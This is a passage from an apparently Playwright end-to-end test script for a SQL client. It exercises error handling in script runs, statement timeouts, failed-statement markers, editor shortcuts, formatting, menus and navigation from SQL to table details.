  await paused.getByRole("button", { name: "Skip and continue" }).click();
  await paused.waitFor({ state: "detached" });
  await panel.locator(".statusline", { hasText: "2 OK, 1 failed, 0 not run" }).waitFor();
  // Stop has the focus; Escape stops too.
  await run(panel);
  paused = page.getByRole("dialog", { name: "Statement 1 failed" });
  await paused.waitFor();
  await page.keyboard.press("Escape");
  await paused.waitFor({ state: "detached" });
  await panel.locator(".statusline", { hasText: "0 OK, 1 failed, 2 not run" }).waitFor();
  await showMessages();
  await panel.getByText("Stopped at statement 1, which failed.").waitFor();
  // A statement timeout of this tab: the endless query is cancelled and the run goes on.
  await runOptions(async (options) => {
    await options.getByRole("radio", { name: "Continue", exact: true }).check();
    await options.getByLabel("Statement timeout (seconds)").fill("1");
    await options.getByLabel("Statement timeout (seconds)").press("Enter");
  });
  await replaceQuery(panel, "with recursive r(i) as (select 1 union all select i + 1 from r) select count(*) from r;\nselect 'after the timeout';");
  await run(panel);
  await panel.locator(".statusline", { hasText: "1 OK, 1 failed, 0 not run" }).waitFor({ timeout: 30_000 });
  await showMessages();
  await panel.getByText("Statement 1: timed out.", { exact: false }).waitFor();
  await runOptions((options) => options.getByRole("button", { name: "Use the defaults" }).click());
  assert.match(await actions.getByRole("button", { name: "Run options" }).getAttribute("title"), /Stop/);
  // The default comes from Settings › Scripts.
  await withSettings("scripts", async (settings) => {
    await settings.getByRole("radio", { name: "Continue with the next statement" }).check();
    await page.waitForFunction(() => document.querySelector('input[name="scriptOnError"][value="continue"]')?.checked && !document.querySelector('input[name="scriptOnError"]')?.matches(":disabled"));
    assert.equal(await settings.getByRole("checkbox", { name: /Notify me when a long run finishes/ }).isChecked(), false, "notifications are opt-in");
  });
  assert.match(await actions.getByRole("button", { name: "Run options" }).getAttribute("title"), /Continue/);
  await withSettings("scripts", async (settings) => {
    await settings.getByRole("radio", { name: "Stop the script" }).check();
    await page.waitForFunction(() => document.querySelector('input[name="scriptOnError"][value="stop"]')?.checked && !document.querySelector('input[name="scriptOnError"]')?.matches(":disabled"));
  });

  // Two runs paused on an error at once ask one after the other (SDB-139): each tab gets its own
  // question, named after the tab, and answering the first shows the second instead of leaving
  // a run paused with no question.
  {
    const original = await page.locator(".tabbar .tab.active").getAttribute("id");
    await withSettings("scripts", async (settings) => {
      await settings.getByRole("radio", { name: "Ask: stop, skip or skip all" }).check();
      await page.waitForFunction(() => document.querySelector('input[name="scriptOnError"][value="ask"]')?.checked && !document.querySelector('input[name="scriptOnError"]')?.matches(":disabled"));
    });
    // Tab A counts for a few seconds before its failing statement; tab B fails at once.
    const slowA = await newQuery(
      "Shop (SQLite)",
      "with recursive r(i) as (select 1 union all select i + 1 from r where i < 10000000) select count(*) from r;\nselect * from no_such_table_a;\nselect 1;",
    );
    const tabA = page.locator(".tabbar .tab.active");
    const idA = await tabA.getAttribute("id");
    const labelA = await tabA.getAttribute("title");
    await newQuery("Shop (SQLite)", "select * from no_such_table_b;\nselect 2;");
    const tabB = page.locator(".tabbar .tab.active");
    const idB = await tabB.getAttribute("id");
    const labelB = await tabB.getAttribute("title");
    await page.locator(`#${idA}`).click();
    await run(slowA);
    await page.locator(`#${idB}`).click();
    await run(page.locator(".tab-panel:not([hidden])"));
    const askedB = page.getByRole("dialog", { name: `Statement 1 failed in ${labelB}` });
    await askedB.getByText("no such table: no_such_table_b", { exact: false }).waitFor();
    // Tab A fails while B's question is open: its question waits behind it.
    // Its panel (hidden) says when the core paused it at statement 2: its question is asked by
    // then, and waits behind B's.
    await page.waitForFunction(
      (pane) => document.querySelector(`#${pane} .editor-tab > .sr-only[role="status"]`)?.textContent === "Paused at statement 2",
      `pane-${idA.replace(/^workspace-/, "")}`,
      { timeout: 60_000 },
    );
    await twoFrames();
    assert.equal(await page.getByRole("dialog", { name: `Statement 2 failed in ${labelA}` }).count(), 0, "A's question waits for its turn");
    await shot("sdb-139-two-paused-runs-first");
    await askedB.getByRole("button", { name: "Skip and continue" }).click();
    const askedA = page.getByRole("dialog", { name: `Statement 2 failed in ${labelA}` });
    await askedA.getByText("no such table: no_such_table_a", { exact: false }).waitFor();
    await askedA.getByText("1 statement after it has not run yet.").waitFor();
    // Settings cannot open over a question: the dark look is put on the page for the
    // screenshot alone, as the theme setting does (preferences.ts applyTheme: the attribute,
    // then the event the grid repaints on), and taken off again.
    await lookOf("dark");
    await shot("sdb-139-two-paused-runs-second-dark");
    await lookOf("light");
    await askedA.getByRole("button", { name: "Stop" }).click();
    await askedA.waitFor({ state: "detached" });
    // Both runs ended as answered.
    await page.locator(".tab-panel:not([hidden]) .statusline", { hasText: "1 OK, 1 failed, 0 not run" }).waitFor();
    await page.locator(`#${idA}`).click();
    await page.locator(".tab-panel:not([hidden]) .statusline", { hasText: "1 OK, 1 failed, 1 not run" }).waitFor();
    for (const id of [idA, idB]) {
      await page.locator(`#${id}`).click();
      await page.locator(".tabbar .tab.active .close").click();
      await page.locator(`#${id}`).waitFor({ state: "detached" });
    }
    await page.locator(`#${original}`).click();
    await withSettings("scripts", async (settings) => {
      await settings.getByRole("radio", { name: "Stop the script" }).check();
      await page.waitForFunction(() => document.querySelector('input[name="scriptOnError"][value="stop"]')?.checked && !document.querySelector('input[name="scriptOnError"]')?.matches(":disabled"));
    });
  }

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step, with the run options of
  // the script runs step (functions, kept when it is left out).
  step("script runs: the failed statements listed and marked, and the rest run past errors (SDB-570)", { needs: ["history: successes, error", "error with its position underlined"] });
  {
    // Ten statements, one per line; the 3rd and the 7th repeat a key, the 9th asks first.
    const tenStatements = (table) => [
      `create temp table ${table} (id integer primary key);`,
      ...[1, 1, 2, 3, 4, 2, 5].map((id) => `insert into ${table} values (${id});`),
      `delete from ${table};`,
      `select count(*) from ${table};`,
    ].join("\n");
    const markers = panel.locator(".cm-gutters .cm-lint-marker-error");
    const runRest = panel.getByRole("button", { name: "Run the rest, continuing past errors" });
    // Cancel has the focus in the question, so Enter would cancel: "Run anyway" is clicked (by
    // its exact name, so a pause before it set in Settings is waited out).
    const confirmRisk = async () => {
      const asked = page.getByRole("dialog", { name: "Run these statements?" });
      await asked.getByText("DELETE without WHERE: deletes every row").waitFor();
      await asked.getByRole("button", { name: "Run anyway", exact: true }).click();
      await asked.waitFor({ state: "detached" });
    };
    // Going on past errors: both failures listed after the summary, with their lines, and both
    // marked in the editor; a click on one goes there. No statement timeout of an earlier step
    // stays on the tab: the connection's.
    await runOptions(async (options) => {
      await options.getByLabel("Statement timeout (seconds)").fill("");
      await options.getByLabel("Statement timeout (seconds)").press("Enter");
      await options.getByRole("radio", { name: "Continue", exact: true }).check();
    });
    await replaceQuery(panel, tenStatements("listed_on"));
    await run(panel);
    await confirmRisk();
    await panel.locator(".statusline", { hasText: "8 OK, 2 failed, 0 not run" }).waitFor();
    await showMessages();
    await panel.getByText("10 statements: 8 OK, 2 failed, 0 not run", { exact: false }).waitFor();
    await panel.getByText("Failed statements:").waitFor();
    const third = panel.getByRole("button", { name: /^Statement 3, line 3: UNIQUE constraint failed/ });
    const seventh = panel.getByRole("button", { name: /^Statement 7, line 7: UNIQUE constraint failed/ });
    await third.waitFor();
    await seventh.waitFor();
    await page.waitForFunction(() => document.querySelectorAll(".tab-panel:not([hidden]) .cm-gutters .cm-lint-marker-error").length === 2);
    assert.equal(await runRest.count(), 0, "a run that went on past errors has no rest to run");
    await shot("sdb-570-failed-statements");
    await seventh.click();
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .cm-activeLineGutter")?.textContent === "7");
    await third.click();
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .cm-activeLineGutter")?.textContent === "3");
    // The marks were for the text as it ran: an edit takes them away, and the list's links.
    await page.keyboard.press("End");
    await page.keyboard.insertText(" ");
    await page.waitForFunction(() => document.querySelectorAll(".tab-panel:not([hidden]) .cm-gutters .cm-lint-marker-error").length === 0);
    assert.equal(await third.count(), 0, "the list no longer points into the edited text");

    // Stopping at the first failure: it alone is marked, and the stop offers the rest and the
    // tab's choice of what a failure does.
    await runOptions((options) => options.getByRole("button", { name: "Use the defaults" }).click());
    await replaceQuery(panel, tenStatements("listed_stop"));
    await run(panel);
    await confirmRisk();
    await panel.locator(".statusline", { hasText: "2 OK, 1 failed, 7 not run" }).waitFor();
    await showMessages();
    await panel.getByText("Stopped at statement 3, which failed.").waitFor();
    assert.equal(await markers.count(), 1, "only the statement that ran and failed is marked");
    await panel.getByRole("button", { name: "When a statement fails…" }).click();
    const options = page.getByRole("dialog", { name: "Run options for this tab" });
    await options.getByRole("group", { name: "When a statement fails" }).waitFor();
    await page.keyboard.press("Escape");
    await options.waitFor({ state: "detached" });
    // The rest is a new run: the guard asks again, and it goes on past the 7th's failure.
    await runRest.click();
    await confirmRisk();
    await panel.locator(".statusline", { hasText: "6 OK, 1 failed, 0 not run" }).waitFor();
    await showMessages();
    await panel.getByText("7 statements: 6 OK, 1 failed, 0 not run", { exact: false }).waitFor();
    // Listed as the rest run's 4th statement, on the editor's line 7, and marked there alone.
    const restFailure = panel.getByRole("button", { name: /^Statement 4, line 7: UNIQUE constraint failed/ });
    await restFailure.waitFor();
    await page.waitForFunction(() => document.querySelectorAll(".tab-panel:not([hidden]) .cm-gutters .cm-lint-marker-error").length === 1);
    await restFailure.click();
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .cm-activeLineGutter")?.textContent === "7");
    assert.equal(await runRest.count(), 0, "the rest went to the end: nothing more to run");
  }

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step.
  step("SQL editor: VS Code line and multi-cursor shortcuts", { needs: ["history: successes, error", "error with its position underlined"] });
  await replaceQuery(panel, "first\nsecond");
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Shift+Alt+ArrowDown");
  assert.equal(await sqlEditor.innerText(), "first\nfirst\nsecond");
  await page.keyboard.press("Control+z");
  assert.equal(await sqlEditor.innerText(), "first\nsecond");
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Control+Alt+ArrowDown");
  await page.keyboard.insertText("x");
  assert.equal(await sqlEditor.innerText(), "xfirst\nxsecond");

  await replaceQuery(panel, "word word words word");
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Control+d");
  await page.keyboard.press("Control+d");
  await page.keyboard.insertText("item");
  assert.equal(await sqlEditor.innerText(), "item item words word");
  await replaceQuery(panel, "word word words word");
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Control+Shift+l");
  await page.keyboard.insertText("item");
  assert.equal(await sqlEditor.innerText(), "item item words item");
  await replaceQuery(panel, "word word words word");
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Shift+ArrowRight");
  await page.keyboard.press("Control+Shift+l");
  await page.keyboard.insertText("X");
  assert.equal(await sqlEditor.innerText(), "Xord Xord Xords Xord");

  await replaceQuery(panel, "aaaa\nbbbb\ncccc");
  const linePoint = async (lineIndex, offset) => panel.locator(".cm-line").nth(lineIndex).evaluate((line, index) => {
    const walker = document.createTreeWalker(line, NodeFilter.SHOW_TEXT);
    let node = walker.nextNode();
    let remaining = index;
    while (node && remaining > node.textContent.length) {
      remaining -= node.textContent.length;
      node = walker.nextNode();
    }
    const range = document.createRange();
    range.setStart(node, remaining);
    range.collapse(true);
    const box = range.getBoundingClientRect();
    return { x: box.left, y: (box.top + box.bottom) / 2 };
  }, offset);
  let firstPoint = await linePoint(0, 0);
  let secondPoint = await linePoint(1, 0);
  await page.mouse.click(firstPoint.x, firstPoint.y);
  await page.keyboard.down("Alt");
  await page.mouse.click(secondPoint.x, secondPoint.y);
  await page.keyboard.up("Alt");
  await page.keyboard.insertText("X");
  assert.equal(await sqlEditor.innerText(), "Xaaaa\nXbbbb\ncccc");

  await replaceQuery(panel, "aaaa\nbbbb\ncccc");
  firstPoint = await linePoint(0, 0);
  const lastPoint = await linePoint(2, 2);
  await page.mouse.move(firstPoint.x, firstPoint.y);
  await page.keyboard.down("Shift");
  await page.keyboard.down("Alt");
  await page.mouse.down();
  await page.mouse.move(lastPoint.x, lastPoint.y, { steps: 5 });
  await page.mouse.up();
  await page.keyboard.up("Alt");
  await page.keyboard.up("Shift");
  await page.keyboard.insertText("X");
  assert.equal(await sqlEditor.innerText(), "Xaa\nXbb\nXcc");

  // A normal click followed by Shift+Alt+click uses the first position as the anchor.
  await replaceQuery(panel, "aaaa\nbbbb\ncccc");
  firstPoint = await linePoint(0, 0);
  let endPoint = await linePoint(2, 2);
  await page.mouse.click(firstPoint.x, firstPoint.y);
  await page.keyboard.down("Shift");
  await page.keyboard.down("Alt");
  await page.mouse.click(endPoint.x, endPoint.y);
  await page.keyboard.up("Alt");
  await page.keyboard.up("Shift");
  await page.keyboard.insertText("X");
  assert.equal(await sqlEditor.innerText(), "Xaa\nXbb\nXcc");

  // Both endpoints can also be clicked while keeping the modifiers pressed.
  await replaceQuery(panel, "aaaa\nbbbb\ncccc");
  firstPoint = await linePoint(0, 0);
  endPoint = await linePoint(2, 2);
  await page.keyboard.down("Shift");
  await page.keyboard.down("Alt");
  await page.mouse.click(firstPoint.x, firstPoint.y);
  await page.mouse.click(endPoint.x, endPoint.y);
  await page.keyboard.up("Alt");
  await page.keyboard.up("Shift");
  await page.keyboard.insertText("X");
  assert.equal(await sqlEditor.innerText(), "Xaa\nXbb\nXcc");

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step.
  step("format: Shift+Alt+F and the Format button, one undo step, errors shown", { needs: ["history: successes, error", "error with its position underlined"] });
  await replaceQuery(panel, "select id, total from orders where total > 100 and id < 5");
  await page.keyboard.press("Shift+Alt+F");
  const formatted = "select\n  id,\n  total\nfrom\n  orders\nwhere\n  total > 100\n  and id < 5";
  await page.waitForFunction(([el, text]) => el.innerText === text, [await sqlEditor.elementHandle(), formatted]);
  assert.equal(await sqlEditor.innerText(), formatted);
  await shot("05e-formatted");
  await page.keyboard.press("Control+z");
  assert.equal(await sqlEditor.innerText(), "select id, total from orders where total > 100 and id < 5");
  await replaceQuery(panel, "select 'unterminated");
  await panel.getByRole("button", { name: "Format", exact: true }).click();
  await panel.getByRole("alert").filter({ hasText: "Could not format" }).waitFor();
  assert.equal(await sqlEditor.innerText(), "select 'unterminated");

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step.
  step("editor actions: keyboard menu, snippets, comments, transforms and core statement selection", { needs: ["history: successes, error", "error with its position underlined"] });
  {
    const menu = page.getByRole("menu", { name: "Editor actions" });
    const editorText = async (text) => { await page.waitForFunction((expected) => [...document.querySelectorAll('.tab-panel:not([hidden]) .cm-content .cm-line')].map((line) => line.textContent).join("\n") === expected, text); };
    // An item of the editor menu, or of one of its submenus (SDB-438), opened with a click.
    const menuAction = async (name, submenu) => {
      await panel.getByRole("button", { name: "Editor actions", exact: true }).click();
      if (submenu) await menu.getByRole("menuitem", { name: `${submenu} ▸`, exact: true }).click();
      await menu.getByRole("menuitem", { name, exact: true }).click();
    };
    await replaceQuery(panel, "select 'before' as value;");
    await shot("05e-editor-initial-light");
    await setTheme("dark", "dark");
    await shot("05e-editor-initial-dark");
    await setTheme("light", "light");
    await replaceQuery(panel, "sel");
    await page.keyboard.press("Tab");
    await editorText("SELECT columns FROM table;");
    await page.keyboard.insertText("id");
    await page.keyboard.press("Tab");
    await page.keyboard.insertText("orders");
    await editorText("SELECT id FROM orders;");
    await page.keyboard.press("Shift+Tab");
    await page.waitForFunction(() => getSelection().toString() === "id");
    await replaceQuery(panel, "select 'α;β' as value;\nselect 2;");
    await page.keyboard.press("Control+Home");
    await menuAction("Select current statement", "Selection");
    await page.waitForFunction(() => getSelection().toString() === "select 'α;β' as value");
    const before = await page.evaluate(() => window.__copied.length);
    await menuAction("Copy current statement");
    assert.equal(await copied(before + 1), "select 'α;β' as value");
    await page.evaluate(() => { window.__savedClipboardWrite = navigator.clipboard.writeText; navigator.clipboard.writeText = async () => { throw new Error("Clipboard access refused"); }; });
    await menuAction("Copy current statement");
    await panel.getByRole("alert").filter({ hasText: "Could not perform editor action: Clipboard access refused" }).waitFor();
    await page.evaluate(() => { navigator.clipboard.writeText = window.__savedClipboardWrite; });
    await replaceQuery(panel, "select id from orders");
    await page.keyboard.press("Control+/");
    await editorText("-- select id from orders");
    await menuAction("Toggle line comment");
    await editorText("select id from orders");
    await page.keyboard.press("Control+A");
    await menuAction("Toggle block comment", "Selection");
    assert.match(await sqlEditor.innerText(), /^\/\*/);
    await page.keyboard.press("Control+z");
    await page.keyboard.press("Control+A");
    await menuAction("Convert to upper case", "Selection");
    await editorText("SELECT ID FROM ORDERS");
    await menuAction("Convert to lower case", "Selection");
    await editorText("select id from orders");
    await replaceQuery(panel, "O'Reilly\n漢字\n");
    await page.keyboard.press("Control+A");
    await menuAction("Lines to quoted list", "Selection");
    await editorText("'O''Reilly', '漢字', ''");
    await page.keyboard.press("Control+z");
    await editorText("O'Reilly\n漢字\n");
    await replaceQuery(panel, "");
    await page.keyboard.type("(");
    await editorText("()");
    await replaceQuery(panel, "SELECT (\n  SELECT 1\n);");
    await page.keyboard.press("Control+Home");
    await menuAction("Fold selection", "Selection");
    await panel.locator(".cm-foldPlaceholder").waitFor();
    await menuAction("Unfold selection", "Selection");
    await panel.locator(".cm-foldPlaceholder").waitFor({ state: "detached" });
    await replaceQuery(panel, "(select 1)");
    await page.keyboard.press("Control+Home");
    await menuAction("Go to matching bracket", "Go to");
    await page.keyboard.insertText("X");
    await editorText("(select 1)X");
    await replaceQuery(panel, "orders orders orders");
    await page.keyboard.press("Control+Home");
    await page.keyboard.press("ArrowRight");
    for (const theme of ["light", "dark"]) {
      await setTheme(theme, theme);
      await sqlEditor.focus();
      await page.waitForFunction(() => document.querySelectorAll('.tab-panel:not([hidden]) .cm-selectionMatch').length === 3);
      const highlights = await panel.locator(".cm-selectionMatch").evaluateAll((marks) => marks.map((mark) => ({
        main: mark.classList.contains("cm-selectionMatch-main"),
        background: getComputedStyle(mark).backgroundColor,
        outline: getComputedStyle(mark).outlineStyle,
      })));
      assert.equal(highlights.filter((mark) => mark.main).length, 1);
      assert.equal(highlights.find((mark) => mark.main).background, "rgba(0, 0, 0, 0)");
      assert.equal(highlights.find((mark) => mark.main).outline, "none");
      assert.ok(highlights.filter((mark) => !mark.main).every((mark) => mark.background !== "rgba(0, 0, 0, 0)"));
      await shot(`05e-editor-occurrences-${theme}`);
      await page.keyboard.press("Control+Shift+L");
      await page.waitForFunction(() => document.querySelectorAll('.tab-panel:not([hidden]) .cm-selectionBackground').length === 3);
      await page.keyboard.press("Control+f");
      await panel.locator('.cm-search input[name="search"]').fill("orders");
      await page.waitForFunction(() => document.querySelectorAll('.tab-panel:not([hidden]) .cm-searchMatch').length === 3);
      await page.keyboard.press("Escape");
      await sqlEditor.focus();
      await page.keyboard.press("Control+Home");
      await page.keyboard.press("ArrowRight");
    }
    await setTheme("light", "light");
    // The whole menu from the keyboard (SDB-438): its last rows are the View and Session
    // submenus; Right opens one with its first item focused, Left closes it, and Enter on an item
    // of the Go to submenu runs it.
    await replaceQuery(panel, "select 1;\nselect 2;");
    await page.keyboard.press("Control+Home");
    await page.keyboard.press("Shift+F10");
    await menu.waitFor();
    const focusedItem = () => page.evaluate(() => document.activeElement.getAttribute("data-command") ?? document.activeElement.textContent);
    await page.keyboard.press("End");
    assert.equal(await focusedItem(), "Session ▸");
    await page.keyboard.press("ArrowUp");
    assert.equal(await focusedItem(), "View ▸");
    await page.keyboard.press("ArrowRight");
    const viewMenu = page.getByRole("menu", { name: "View", exact: true });
    await viewMenu.waitFor();
    assert.equal(await focusedItem(), "editor.wordWrap");
    await page.keyboard.press("End");
    // The editor's zoom (SDB-389) ends the View submenu.
    assert.equal(await focusedItem(), "editor.zoomReset");
    await shot("sdb-438-editor-menu-submenu");
    await page.keyboard.press("ArrowLeft");
    await viewMenu.waitFor({ state: "detached" });
    assert.equal(await focusedItem(), "View ▸");
    await page.keyboard.press("ArrowUp");
    assert.equal(await focusedItem(), "Go to ▸");
    await page.keyboard.press("Enter");
    await page.getByRole("menu", { name: "Go to", exact: true }).waitFor();
    assert.equal(await focusedItem(), "editor.nextStatement");
    await page.keyboard.press("Enter");
    await menu.waitFor({ state: "detached" });
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .cm-activeLine")?.textContent === "select 2;");
    assert.equal(await sqlEditor.evaluate((el) => el === document.activeElement), true);
    await page.keyboard.press("Shift+F10");
    await menu.waitFor();
    await page.keyboard.press("Escape");
    assert.equal(await sqlEditor.evaluate((el) => el === document.activeElement), true);
    await withSettings("editor", async (settings) => {
      const choose = async (name, value) => { const input = settings.locator(`[name="${name}"]`); await input.selectOption(value); await page.waitForFunction((name) => !document.querySelector(`[name="${name}"]`).disabled, name); };
      await choose("editorFont", "Consolas");
      await choose("editor-fontSize", "16");
      await choose("editor-lineHeight", "24");
      await choose("editor-tabSize", "4");
      await choose("editor-keywordCase", "upper");
      await choose("editor-indent", "4");
      await choose("editor-commaPosition", "leading");
      await shot("05e-editor-settings-light");
    });
    await replaceQuery(panel, "select id, total from orders");
    await page.keyboard.press("Shift+Alt+F");
    await editorText("SELECT\n    id\n    , total\nFROM\n    orders");
    assert.equal(await sqlEditor.evaluate((el) => getComputedStyle(el.closest('.cm-editor')).fontSize), "16px");
    await page.keyboard.press("Alt+z");
    await page.waitForFunction(() => document.querySelector('.tab-panel:not([hidden]) .cm-lineWrapping') !== null);
    await panel.getByRole("button", { name: "Editor actions", exact: true }).click();
    await shot("05e-editor-actions-light");
    await page.keyboard.press("Escape");
    await setTheme("dark", "dark");
    await panel.getByRole("button", { name: "Editor actions", exact: true }).click();
    await shot("05e-editor-actions-dark");
    await page.keyboard.press("Escape");
    await withSettings("editor", async () => { await shot("05e-editor-settings-dark"); });
    await setTheme("light", "light");
    await withSettings("editor", async (settings) => {
      const choose = async (name, value) => { const input = settings.locator(`[name="${name}"]`); await input.selectOption(value); await page.waitForFunction((name) => !document.querySelector(`[name="${name}"]`).disabled, name); };
      await choose("editorFont", "system"); await choose("editor-fontSize", "13"); await choose("editor-lineHeight", "18");
      await choose("editor-tabSize", "2"); await choose("editor-keywordCase", "preserve"); await choose("editor-indent", "2"); await choose("editor-commaPosition", "trailing");
      await settings.locator('[name="editor-wordWrap"]').click();
      await page.waitForFunction(() => { const input = document.querySelector('[name="editor-wordWrap"]'); return !input.checked && !input.disabled; });
    });
    for (const theme of ["light", "dark"]) {
      await setTheme(theme, theme);
      await replaceQuery(panel, "select total from orders");
      await page.keyboard.press("Control+A");
      await page.keyboard.press("Control+Shift+P");
      const editorPalette = page.getByRole("dialog", { name: "Command palette" });
      await editorPalette.getByRole("combobox").fill("convert upper");
      const action = editorPalette.locator('[data-command="editor.upperCase"]');
      await action.waitFor();
      assert.equal(await action.locator(".menu-shortcut").innerText(), "Ctrl+Shift+Alt+U");
      await shot(`05e-editor-palette-${theme}`);
      await page.keyboard.press("Enter");
      await editorPalette.waitFor({ state: "detached" });
      await editorText("SELECT TOTAL FROM ORDERS");
    }
    await setTheme("light", "light");
    await replaceQuery(panel, "select 'unterminated");
  }

  // Needs (e2e/steps.mjs): Shop's history is off, as the history-disabled step left it.
  step("from SQL to the object: hover a column and a table, Ctrl+click a table name, the outline and next statement", { needs: ["history disabled: successful and failed SQL leave no entries"] });
  {
    // A tab of its own, closed at the end: the tab the steps around use is shown again.
    const tabBefore = await page.locator(".tabbar .tab").evaluateAll((tabs) => tabs.findIndex((tab) => tab.classList.contains("active")));
    assert.ok(tabBefore >= 0);
    // The tab connects when it first runs, and its catalog is read after that. (History
    // saving is off for this connection here, so the run is not recorded.)
    assert.equal(await historySaving("Shop (SQLite)"), false);
    const namesPanel = await newQuery("Shop (SQLite)", "select o.id, o.total\nfrom orders o\njoin customer c on c.id = o.customer_id;\n\nselect name from customer;");
    await run(namesPanel);
    await namesPanel.locator(".result-tabs button", { hasText: "Result 2" }).waitFor();
    await namesPanel.getByText(/^Connected/).first().waitFor();
    const namesTab = await page.locator(".tabbar .tab.active").innerText();
    const at = async (lineIndex, offset) => namesPanel.locator(".cm-line").nth(lineIndex).evaluate((line, index) => {
      const walker = document.createTreeWalker(line, NodeFilter.SHOW_TEXT);
      let node = walker.nextNode();
      let remaining = index;
      while (node && remaining > node.textContent.length) {
        remaining -= node.textContent.length;
        node = walker.nextNode();
      }
      const range = document.createRange();
      range.setStart(node, remaining);
      range.setEnd(node, Math.min(node.textContent.length, remaining + 1));
      const box = range.getBoundingClientRect();
      return { x: (box.left + box.right) / 2, y: (box.top + box.bottom) / 2 };
    }, offset);
    const hover = page.locator(".sql-hover");
    // The catalog is read in the background: until a table's columns are there, a hover over
    // one of them shows nothing. Move away and back until it does.
    const hoverUntil = async (lineIndex, offset, text) => {
      for (let i = 0; i < 60; i++) {
        const point = await at(lineIndex, offset);
        await page.mouse.move(point.x + 120, point.y + 160);
        await page.mouse.move(point.x, point.y, { steps: 3 });
        const shown = await hover.filter({ hasText: text }).waitFor({ timeout: 1500 }).then(() => true, () => false);
        if (shown) return;
      }
      throw new Error(`no hover with "${text}"`);
    };
    // `total` in `o.total`: its type and its table, through the alias.
    await hoverUntil(0, 16, "Column of main.orders");
    assert.match(await hover.innerText(), /total\s*REAL/i);
    assert.match(await hover.innerText(), /NOT NULL/);
    await shot("05f-editor-hover-column");
    // `orders` in the FROM: the table's columns and types.
    await hoverUntil(1, 7, "main.orders");
    {
      const text = await hover.innerText();
      assert.match(text, /customer_id\s*INTEGER/i);
      assert.match(text, /created\s*TEXT/i);
      assert.match(text, /Ctrl\+click or F12 opens its details/);
    }
    // A bare column of one visible table: `name` is customer's.
    await hoverUntil(4, 8, "Column of main.customer");
    // A keyword shows nothing.
    {
      const point = await at(0, 2);
      await page.mouse.move(point.x, point.y, { steps: 3 });
      await page.waitForTimeout(700);
      assert.equal(await hover.count(), 0);
    }
    const ctrlClick = async (lineIndex, offset) => {
      const point = await at(lineIndex, offset);
      await page.keyboard.down("Control");
      await page.mouse.click(point.x, point.y);
      await page.keyboard.up("Control");
    };
    const details = page.locator(".tab-panel:not([hidden]) .table-details-view");
    const backToQuery = async () => {
      await page.keyboard.press("Control+w");
      await page.locator(".tabbar .tab", { hasText: namesTab }).click();
      await namesPanel.locator(".cm-content").waitFor();
    };
    // Ctrl+click on the table's name opens its details in a tab of its own.
    await ctrlClick(1, 7);
    await details.waitFor();
    await details.locator('.object-bar .object-name[title="main.orders"]').waitFor();
    await details.getByText("customer_id").first().waitFor();
    await shot("05f-editor-ctrl-click-details");
    // A table's structure is one plain object panel (ADR-100, point 2): a --line border and no
    // shadow, the object bar first (logo, connection, schema.object, the section, its tools at
    // the right), then its rows divided by a line and the list; no boxed heading.
    {
      const look = await details.locator(".object-panel").evaluate((el) => {
        const style = getComputedStyle(el);
        const probe = document.createElement("span");
        probe.style.borderColor = getComputedStyle(document.documentElement).getPropertyValue("--line").trim();
        document.body.append(probe);
        const line = getComputedStyle(probe).borderTopColor;
        probe.remove();
        const bar = el.querySelector(":scope > .object-bar");
        return {
          first: el.firstElementChild?.classList[0] ?? null,
          last: el.lastElementChild?.classList[0] ?? null,
          shadow: style.boxShadow,
          radius: style.borderTopLeftRadius,
          border: style.borderTopColor,
          line,
          logo: !!bar?.querySelector(".object-source .engine-icon"),
          connection: bar?.querySelector(".object-connection")?.textContent ?? "",
          section: bar?.querySelector(".object-section")?.textContent ?? "",
          refresh: [...(bar?.querySelectorAll(".object-tools button") ?? [])].map((b) => b.textContent),
          boxes: el.querySelectorAll(".table-details-heading, .table-details-path").length,
        };
      });
      assert.equal(look.first, "object-bar", JSON.stringify(look));
      assert.equal(look.last, "table-details-scroll", JSON.stringify(look));
      assert.equal(look.shadow, "none", "a structure panel is plain");
      assert.equal(look.radius, "8px", "--radius-panel");
      assert.equal(look.border, look.line, "the plain panel's border is --line");
      assert.ok(look.logo && look.connection.startsWith("Shop") && look.section === "Columns", JSON.stringify(look));
      assert.ok(look.refresh.includes("Refresh") && look.refresh.includes("Edit columns…"), JSON.stringify(look));
      assert.equal(look.boxes, 0, JSON.stringify(look));
      await shot("sdb-611-structure-light");
      // Through Settings, as a user switches it (SDB-607).
      await setTheme("dark", "dark");
      await shot("sdb-611-structure-dark");
      await setTheme("light", "light");
    }
    await backToQuery();
    // Through the alias too: `o` in `o.total`.
    await ctrlClick(0, 13);
    await details.locator('.object-bar .object-name[title="main.orders"]').waitFor();
    await backToQuery();
    // On something that is not a table, Ctrl+click still adds a cursor.
    await namesPanel.locator(".cm-content").click();
    await page.keyboard.press("Control+Home");
    await ctrlClick(2, 2);
    await page.waitForFunction(() => document.querySelectorAll(".tab-panel:not([hidden]) .cm-cursor").length === 2);
    await page.keyboard.press("Escape");
    // The outline: one row per statement as the core splits the script; a row moves the cursor.
    await namesPanel.locator(".cm-content").click();
    await page.keyboard.press("Control+Shift+o");
    const outline = namesPanel.getByRole("complementary", { name: "Outline" });
    await outline.waitFor();
    await outline.getByRole("button", { name: "Line 1: select o.id, o.total from orders o join customer c on c.id = o.customer_id" }).waitFor();
    assert.equal(await outline.locator(".script-outline-entry").count(), 2);
    const activeLine = (number) => page.waitForFunction((n) => document.querySelector(".tab-panel:not([hidden]) .cm-activeLineGutter")?.textContent === String(n), number);
    await outline.getByRole("button", { name: "Line 5: select name from customer" }).click();
    await activeLine(5);
    // The panel keeps its width whatever the statements' length.
    assert.ok((await outline.boundingBox()).width <= 260, "the outline is a narrow panel");
    // Both looks, put on the page for the screenshots alone and put back.
    {
      const themeNow = await page.locator("html").getAttribute("data-theme");
      for (const theme of ["light", "dark"]) {
        await lookOf(theme);
        await hoverUntil(1, 7, "main.orders");
        await shot(`05f-editor-outline-and-hover-${theme}`);
      }
      await lookOf(themeNow);
      const away = await at(4, 2);
